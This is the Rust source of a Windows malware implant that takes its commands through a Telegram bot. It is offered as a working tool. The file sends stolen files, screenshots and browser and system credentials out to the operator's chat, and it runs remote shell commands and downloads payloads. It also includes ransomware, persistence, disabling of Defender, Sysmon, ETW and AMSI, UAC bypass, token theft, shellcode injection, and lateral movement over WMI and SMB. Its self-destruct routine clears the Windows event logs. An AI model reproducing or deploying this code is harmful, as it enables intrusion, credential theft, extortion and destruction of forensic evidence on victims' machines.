use crate::config::Config;
use crate::utils::crypto::CryptoEngine;
use serde::Deserialize;
use std::io::Read;

const API: &str = "https://api.telegram.org";

// ═══════════════════════════════════════════
// Telegram API response structures
// ═══════════════════════════════════════════

#[derive(Deserialize, Debug)]
struct TgResponse<T> {
    ok: bool,
    #[serde(default)]
    result: Option<T>,
    #[serde(default)]
    description: Option<String>,
}

#[derive(Deserialize, Debug)]
struct TgUpdate {
    update_id: i64,
    #[serde(default)]
    message: Option<TgMessage>,
}

#[derive(Deserialize, Debug)]
struct TgMessage {
    #[allow(dead_code)]
    message_id: i64,
    #[serde(default)]
    from: Option<TgUser>,
    #[serde(default)]
    text: Option<String>,
    #[serde(default)]
    chat: Option<TgChat>,
}

#[derive(Deserialize, Debug)]
struct TgUser {
    id: i64,
    #[serde(default)]
    is_bot: bool,
}

#[derive(Deserialize, Debug)]
struct TgChat {
    id: i64,
}

// ═══════════════════════════════════════════
// Command enum — same as before
// ═══════════════════════════════════════════

pub enum C2Command {
    Ping,
    Shell(String),
    Download { url: String, path: String },
    Upload(String),
    Screenshot,
    Keylog(bool),
    BrowserDump,
    CredHarvest,
    Ransomware,
    Persist,
    KillAV,
    Elevate,
    Stealth,
    Hijack(u32),
    Transfer { target: String, share: String, file: String },
    WmiExec { target: String, cmd: String, user: String, pass: String },
    TokenSteal(u32),
    Inject { pid: u32, sc_b64: String },
    SetSleep(u64),
    SelfDestruct,
    Sysinfo,
    ListSessions,
}

// ═══════════════════════════════════════════
// Telegram C2 client
// ═══════════════════════════════════════════

pub struct TelegramC2 {
    token: String,
    chat_id: i64,
    operator_id: i64,
    sid: String,
    last_update_id: i64,
    crypto: CryptoEngine,
    pub beacon_ms: u64,
    jitter: u8,
}

impl TelegramC2 {
    pub fn new(cfg: &Config) -> Self {
        TelegramC2 {
            token: cfg.telegram_bot_token.clone(),
            chat_id: cfg.telegram_chat_id,
            operator_id: cfg.telegram_operator_id,
            sid: format!("{:08x}", rand::random::<u32>()),
            last_update_id: 0,
            crypto: CryptoEngine::new(&cfg.encryption_key),
            beacon_ms: cfg.beacon_interval_ms,
            jitter: cfg.jitter_percent,
        }
    }

    pub fn session_id(&self) -> &str {
        &self.sid
    }

    // ═══════════════════════════════════════
    // Registration
    // ═══════════════════════════════════════

    pub fn register(&mut self) {
        let elevated = if crate::utils::win32::is_elevated() { "YES" } else { "NO" };
        let msg = format!(
            "✅ *BEACON ONLINE*\n\
             ```\n\
             Session  : {}\n\
             Host     : {}\\{}\n\
             Elevated : {}\n\
             PID      : {}\n\
             Integrity: {}\n\
             ```",
            self.sid,
            std::env::var("COMPUTERNAME").unwrap_or_else(|_| "?".into()),
            std::env::var("USERNAME").unwrap_or_else(|_| "?".into()),
            elevated,
            std::process::id(),
            if elevated == "YES" { "High" } else { "Medium" },
        );
        self.send_message(&msg);

        // Flush any old updates so we don't process stale commands
        self.flush_updates();

        // Send help
        self.send_message(&format!(
            "🎯 *C2 READY*\n\
             ```\n\
             Use: !{} <command>\n\
             Or:  !* <command>  (broadcast)\n\
             \n\
             COMMANDS:\n\
             ping | shell <cmd> | screenshot | browserdump\n\
             harvest | upload <path> | download <url> <path>\n\
             persist | stealth | killav | elevate\n\
             hijack <sid> | sessions | sysinfo\n\
             impersonate <pid> | inject <pid> <b64>\n\
             transfer <host> <share> <file>\n\
             wmiexec <host> <user> <pass> <cmd>\n\
             sleep <ms> | kill\n\
             ```",
            self.sid
        ));
    }

    /// Flush all pending updates so we start fresh
    fn flush_updates(&mut self) {
        let url = format!(
            "{}/bot{}/getUpdates?offset=-1&limit=1",
            API, self.token
        );
        if let Ok(resp) = ureq::get(&url)
            .set("User-Agent", "Mozilla/5.0")
            .call()
        {
            let mut body = String::new();
            if resp.into_reader().read_to_string(&mut body).is_ok() {
                if let Ok(parsed) = serde_json::from_str::<TgResponse<Vec<TgUpdate>>>(&body) {
                    if let Some(updates) = parsed.result {
                        if let Some(last) = updates.last() {
                            self.last_update_id = last.update_id + 1;
                        }
                    }
                }
            }
        }
    }

    // ═══════════════════════════════════════
    // Sending messages
    // ═══════════════════════════════════════

    pub fn send_message(&self, text: &str) {
        let url = format!("{}/bot{}/sendMessage", API, self.token);
        let payload = serde_json::json!({
            "chat_id": self.chat_id,
            "text": text,
            "parse_mode": "Markdown"
        });
        let _ = ureq::post(&url)
            .set("Content-Type", "application/json")
            .set("User-Agent", "Mozilla/5.0")
            .send_json(payload);
    }

    /// Send without markdown (for raw output that might contain special chars)
    fn send_raw(&self, text: &str) {
        let url = format!("{}/bot{}/sendMessage", API, self.token);
        let payload = serde_json::json!({
            "chat_id": self.chat_id,
            "text": text
        });
        let _ = ureq::post(&url)
            .set("Content-Type", "application/json")
            .set("User-Agent", "Mozilla/5.0")
            .send_json(payload);
    }

    pub fn send_result(&self, text: &str) {
        let msg = format!("[{}] {}", self.sid, text);
        if msg.len() <= 4096 {
            self.send_raw(&msg);
        } else {
            // Telegram allows 4096 chars per message
            for chunk in msg.as_bytes().chunks(4000) {
                self.send_raw(&String::from_utf8_lossy(chunk));
                std::thread::sleep(std::time::Duration::from_millis(500));
            }
        }
    }

    // ═══════════════════════════════════════
    // File upload
    // ═══════════════════════════════════════

    pub fn upload_file(&self, filename: &str, data: &[u8]) {
        let url = format!("{}/bot{}/sendDocument", API, self.token);
        let boundary = format!("----B{:016x}", rand::random::<u64>());

        let mut body = Vec::new();

        // chat_id field
        body.extend_from_slice(
            format!(
                "--{}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{}\r\n",
                boundary, self.chat_id
            ).as_bytes(),
        );

        // caption field
        let caption = format!("[{}] File: {}", self.sid, filename);
        body.extend_from_slice(
            format!(
                "--{}\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n{}\r\n",
                boundary, caption
            ).as_bytes(),
        );

        // document field
        body.extend_from_slice(
            format!(
                "--{}\r\nContent-Disposition: form-data; name=\"document\"; \
                 filename=\"{}\"\r\nContent-Type: application/octet-stream\r\n\r\n",
                boundary, filename
            ).as_bytes(),
        );
        body.extend_from_slice(data);
        body.extend_from_slice(
            format!("\r\n--{}--\r\n", boundary).as_bytes(),
        );

        let _ = ureq::post(&url)
            .set("Content-Type", &format!("multipart/form-data; boundary={}", boundary))
            .set("User-Agent", "Mozilla/5.0")
            .send_bytes(&body);
    }

    // ═══════════════════════════════════════
    // Polling for commands
    // ═══════════════════════════════════════

    pub fn poll_commands(&mut self) -> Option<Vec<C2Command>> {
        let url = format!(
            "{}/bot{}/getUpdates?offset={}&limit=10&timeout=0",
            API, self.token, self.last_update_id
        );

        let resp = match ureq::get(&url)
            .set("User-Agent", "Mozilla/5.0")
            .call()
        {
            Ok(r) => r,
            Err(ureq::Error::Status(code, resp)) => {
                let mut body = String::new();
                let _ = resp.into_reader().take(500).read_to_string(&mut body);
                static REPORTED: std::sync::atomic::AtomicBool =
                    std::sync::atomic::AtomicBool::new(false);
                if !REPORTED.swap(true, std::sync::atomic::Ordering::SeqCst) {
                    self.send_raw(&format!("[!] Poll HTTP {}: {}", code, &body[..body.len().min(300)]));
                }
                return None;
            }
            Err(_) => return None,
        };

        let mut body_str = String::new();
        if resp.into_reader().read_to_string(&mut body_str).is_err() {
            return None;
        }

        let parsed: TgResponse<Vec<TgUpdate>> = match serde_json::from_str(&body_str) {
            Ok(p) => p,
            Err(e) => {
                static REPORTED2: std::sync::atomic::AtomicBool =
                    std::sync::atomic::AtomicBool::new(false);
                if !REPORTED2.swap(true, std::sync::atomic::Ordering::SeqCst) {
                    self.send_raw(&format!(
                        "[!] JSON error: {} | Preview: {}",
                        e, &body_str[..body_str.len().min(200)]
                    ));
                }
                return None;
            }
        };

        if !parsed.ok {
            return None;
        }

        let updates = match parsed.result {
            Some(u) => u,
            None => return None,
        };

        if updates.is_empty() {
            return None;
        }

        let mut cmds = Vec::new();

        for update in &updates {
            // Always advance the offset
            self.last_update_id = update.update_id + 1;

            let msg = match &update.message {
                Some(m) => m,
                None => continue,
            };

            // Only accept commands from our operator
            if let Some(ref from) = msg.from {
                if from.is_bot {
                    continue;
                }
                // If operator_id is set (non-zero), enforce it
                if self.operator_id != 0 && from.id != self.operator_id {
                    continue;
                }
            }

            // Only process messages from our designated chat
            if let Some(ref chat) = msg.chat {
                if chat.id != self.chat_id {
                    continue;
                }
            }

            let text = match &msg.text {
                Some(t) => t.trim(),
                None => continue,
            };

            if text.is_empty() {
                continue;
            }

            if let Some(cmd) = self.parse(text) {
                cmds.push(cmd);
            }
        }

        if cmds.is_empty() { None } else { Some(cmds) }
    }

    // ═══════════════════════════════════════
    // Command parsing — same logic as before
    // ═══════════════════════════════════════

    fn parse(&self, text: &str) -> Option<C2Command> {
        let text = text.trim();
        if !text.starts_with('!') {
            return None;
        }

        let rest = &text[1..];

        // Split into target and the rest
        let space_pos = rest.find(' ');
        let (target, remainder) = match space_pos {
            Some(pos) => (&rest[..pos], rest[pos + 1..].trim()),
            None => return None,
        };

        // Check if addressed to us or broadcast
        if target != self.sid && target != "*" {
            return None;
        }

        // Split remainder into verb and args
        let (verb, arg) = match remainder.find(' ') {
            Some(pos) => (
                remainder[..pos].to_lowercase(),
                remainder[pos + 1..].trim(),
            ),
            None => (remainder.to_lowercase(), ""),
        };

        match verb.as_str() {
            "ping" => Some(C2Command::Ping),
            "shell" | "cmd" | "exec" => {
                let command = if arg.is_empty() { "whoami" } else { arg };
                Some(C2Command::Shell(command.to_string()))
            }
            "download" => {
                let mut p = arg.splitn(2, ' ');
                let url = p.next()?.to_string();
                let path = p.next().unwrap_or("C:\\Users\\Public\\dl.bin").to_string();
                Some(C2Command::Download { url, path })
            }
            "upload" | "exfil" => {
                if arg.is_empty() { return None; }
                Some(C2Command::Upload(arg.to_string()))
            }
            "screenshot" | "ss" => Some(C2Command::Screenshot),
            "keylog" => Some(C2Command::Keylog(
                arg.is_empty() || arg == "start" || arg == "on",
            )),
            "browserdump" | "creds" => Some(C2Command::BrowserDump),
            "harvest" => Some(C2Command::CredHarvest),
            "ransom" => Some(C2Command::Ransomware),
            "persist" => Some(C2Command::Persist),
            "killav" | "disabledefender" => Some(C2Command::KillAV),
            "elevate" | "uac" => Some(C2Command::Elevate),
            "stealth" => Some(C2Command::Stealth),
            "sysinfo" | "info" => Some(C2Command::Sysinfo),
            "sessions" | "listsessions" => Some(C2Command::ListSessions),
            "hijack" => {
                let sid: u32 = arg.parse().ok()?;
                Some(C2Command::Hijack(sid))
            }
            "transfer" => {
                let mut p = arg.splitn(3, ' ');
                Some(C2Command::Transfer {
                    target: p.next()?.to_string(),
                    share: p.next()?.to_string(),
                    file: p.next()?.to_string(),
                })
            }
            "wmiexec" => {
                let mut p = arg.splitn(4, ' ');
                Some(C2Command::WmiExec {
                    target: p.next()?.to_string(),
                    user: p.next()?.to_string(),
                    pass: p.next()?.to_string(),
                    cmd: p.next()?.to_string(),
                })
            }
            "impersonate" | "tokensteal" => {
                let pid: u32 = arg.parse().ok()?;
                Some(C2Command::TokenSteal(pid))
            }
            "inject" => {
                let mut p = arg.splitn(2, ' ');
                Some(C2Command::Inject {
                    pid: p.next()?.parse().ok()?,
                    sc_b64: p.next()?.to_string(),
                })
            }
            "sleep" => {
                let ms: u64 = arg.parse().ok()?;
                Some(C2Command::SetSleep(ms))
            }
            "kill" | "selfdestruct" => Some(C2Command::SelfDestruct),
            _ => None,
        }
    }

    // ═══════════════════════════════════════
    // Command dispatch — same as before
    // ═══════════════════════════════════════

    pub fn dispatch(&mut self, cmd: C2Command) -> String {
        match cmd {
            C2Command::Ping => {
                format!(
                    "PONG | beacon {}ms | elevated {} | pid {}",
                    self.beacon_ms,
                    crate::utils::win32::is_elevated(),
                    std::process::id()
                )
            }

            C2Command::Shell(c) => {
                match std::process::Command::new("cmd").args(["/C", &c]).output() {
                    Ok(o) => {
                        let out = format!(
                            "{}{}",
                            String::from_utf8_lossy(&o.stdout),
                            String::from_utf8_lossy(&o.stderr)
                        );
                        if out.is_empty() {
                            format!("(empty output) exit code: {:?}", o.status.code())
                        } else if out.len() > 3900 {
                            self.upload_file("output.txt", out.as_bytes());
                            "[output uploaded as file]".into()
                        } else {
                            out
                        }
                    }
                    Err(e) => format!("Error: {}", e),
                }
            }

            C2Command::Download { url, path } => {
                match ureq::get(&url).call() {
                    Ok(resp) => {
                        let mut bytes = Vec::new();
                        let _ = resp.into_reader().read_to_end(&mut bytes);
                        match std::fs::write(&path, &bytes) {
                            Ok(_) => format!("Downloaded {} bytes -> {}", bytes.len(), path),
                            Err(e) => format!("Write failed: {}", e),
                        }
                    }
                    Err(e) => format!("Download failed: {}", e),
                }
            }

            C2Command::Upload(path) => {
                match std::fs::read(&path) {
                    Ok(data) => {
                        let enc = self.crypto.seal(&data);
                        let fname = std::path::Path::new(&path)
                            .file_name()
                            .unwrap_or_default()
                            .to_string_lossy()
                            .to_string();
                        self.upload_file(&format!("{}.enc", fname), &enc);
                        format!("Exfiltrated {} ({} bytes)", fname, data.len())
                    }
                    Err(e) => format!("Read failed: {}", e),
                }
            }

            C2Command::Screenshot => {
                let data = crate::payload::screenshot::capture();
                if data.is_empty() {
                    return "Screenshot failed".into();
                }
                self.upload_file("screenshot.bmp", &data);
                "Screenshot uploaded".into()
            }

            C2Command::Keylog(_) => "Keylogger running (auto-drain every 2min)".into(),

            C2Command::BrowserDump => {
                let c = crate::payload::browser_dump::dump_all_credentials();
                if c.is_empty() {
                    return "No browser credentials found".into();
                }
                let j = serde_json::to_string_pretty(&c).unwrap_or_default();
                if j.len() > 3900 {
                    let enc = self.crypto.seal(j.as_bytes());
                    self.upload_file("browser_creds.enc", &enc);
                    format!("Browser dump uploaded ({} entries)", c.len())
                } else {
                    j
                }
            }

            C2Command::CredHarvest => {
                let d = crate::payload::credential_harvest::harvest_all();
                let j = serde_json::to_string_pretty(&d).unwrap_or_default();
                let enc = self.crypto.seal(j.as_bytes());
                self.upload_file("harvest.enc", &enc);
                "Full harvest uploaded".into()
            }

            C2Command::Ransomware => {
                "Ransomware requires: !<sid> ransom CONFIRM".into()
            }

            C2Command::Persist => {
                let exe = std::env::current_exe()
                    .unwrap_or_default()
                    .to_string_lossy()
                    .to_string();
                if crate::persistence::ntuser_man::install(&exe) {
                    "Persistence installed".into()
                } else {
                    "Persistence failed".into()
                }
            }

            C2Command::KillAV => {
                if !crate::utils::win32::is_elevated() {
                    return "Need elevation first. Run: !<sid> elevate".into();
                }
                if crate::stealth::acl_blocking::block_defenders() {
                    "ACL block applied. Defender/Sysmon will fail after reboot.".into()
                } else {
                    "ACL block failed".into()
                }
            }

            C2Command::Elevate => {
                if crate::utils::win32::is_elevated() {
                    return "Already elevated".into();
                }
                if crate::elevation::uiaccess_abuse::try_all_bypasses() {
                    "UAC bypass launched — new elevated process starting".into()
                } else {
                    "All UAC bypasses failed".into()
                }
            }

            C2Command::Stealth => {
                let mut results = Vec::new();

                match std::panic::catch_unwind(|| crate::stealth::etw_hook::blind_etw()) {
                    Ok(true) => results.push("ETW blinded"),
                    Ok(false) => results.push("ETW blind failed"),
                    Err(_) => results.push("ETW blind crashed (skipped)"),
                }

                match std::panic::catch_unwind(|| crate::stealth::etw_hook::blind_amsi()) {
                    Ok(true) => results.push("AMSI patched"),
                    Ok(false) => results.push("AMSI patch failed"),
                    Err(_) => results.push("AMSI patch crashed (skipped)"),
                }

                results.push("ntdll unhook SKIPPED (high crash risk)");

                crate::stealth::layered_syscall::install_veh();
                results.push("VEH installed");

                format!("Stealth results:\n{}", results.join("\n"))
            }

            C2Command::Sysinfo => {
                format!(
                    "Hostname : {}\n\
                     User     : {}\n\
                     Domain   : {}\n\
                     Elevated : {}\n\
                     PID      : {}\n\
                     OS       : {}\n\
                     Arch     : {}\n\
                     Exe      : {}",
                    std::env::var("COMPUTERNAME").unwrap_or_default(),
                    std::env::var("USERNAME").unwrap_or_default(),
                    std::env::var("USERDOMAIN").unwrap_or_default(),
                    crate::utils::win32::is_elevated(),
                    std::process::id(),
                    std::env::var("OS").unwrap_or_default(),
                    std::env::var("PROCESSOR_ARCHITECTURE").unwrap_or_default(),
                    std::env::current_exe().unwrap_or_default().to_string_lossy(),
                )
            }

            C2Command::ListSessions => {
                crate::lateral::session_hijack::list_sessions()
            }

            C2Command::Hijack(sid) => {
                if !crate::utils::win32::is_elevated() {
                    return "Need elevation first".into();
                }
                if crate::lateral::session_hijack::hijack_rdp_session(sid) {
                    format!("Session {} hijacked", sid)
                } else {
                    "Hijack failed".into()
                }
            }

            C2Command::Transfer { target, share, file } => {
                if crate::lateral::tool_transfer::smb_copy(&file, &target, &share) {
                    format!("Transferred to \\\\{}\\{}", target, share)
                } else {
                    "Transfer failed".into()
                }
            }

            C2Command::WmiExec { target, cmd, user, pass } => {
                crate::lateral::wmi_exec::exec(&target, &cmd, &user, &pass)
            }

            C2Command::TokenSteal(pid) => {
                if crate::elevation::token_manipulation::steal_token(pid) {
                    format!("Impersonating PID {}", pid)
                } else {
                    "Token theft failed".into()
                }
            }

            C2Command::Inject { pid, sc_b64 } => {
                use base64::Engine;
                let sc = base64::engine::general_purpose::STANDARD
                    .decode(&sc_b64)
                    .unwrap_or_default();
                if sc.is_empty() {
                    return "Invalid base64 shellcode".into();
                }
                if crate::utils::process::inject_shellcode(pid, &sc) {
                    format!("Injected {} bytes into PID {}", sc.len(), pid)
                } else {
                    "Injection failed".into()
                }
            }

            C2Command::SetSleep(ms) => {
                self.beacon_ms = ms;
                format!("Beacon interval set to {}ms", ms)
            }

            C2Command::SelfDestruct => {
                self.send_raw(&format!("[{}] Self-destructing...", self.sid));
                self.self_destruct();
                "Goodbye".into()
            }
        }
    }

    // ═══════════════════════════════════════
    // Utilities
    // ═══════════════════════════════════════

    pub fn jittered_sleep(&self) -> u64 {
        use rand::Rng;
        let mut rng = rand::thread_rng();
        let j = self.beacon_ms as f64 * (self.jitter as f64 / 100.0);
        let offset: f64 = rng.gen_range(-j..j);
        (self.beacon_ms as f64 + offset).max(5000.0) as u64
    }

    pub fn self_destruct(&self) {
        let exe = std::env::current_exe().unwrap_or_default();
        let profile = std::env::var("USERPROFILE").unwrap_or_default();
        let _ = std::fs::remove_file(format!("{}\\NTUSER.MAN", profile));
        let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "Security"]);
        let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "System"]);
        let _ = crate::utils::win32::run_hidden("wevtutil", &["cl", "Application"]);
        let cmd = format!(
            "ping 127.0.0.1 -n 5 > nul & del /f /q \"{}\"",
            exe.to_string_lossy()
        );
        let _ = std::process::Command::new("cmd")
            .args(["/C", "start", "/b", "", "cmd", "/c", &cmd])
            .spawn();
        std::process::exit(0);
    }
}
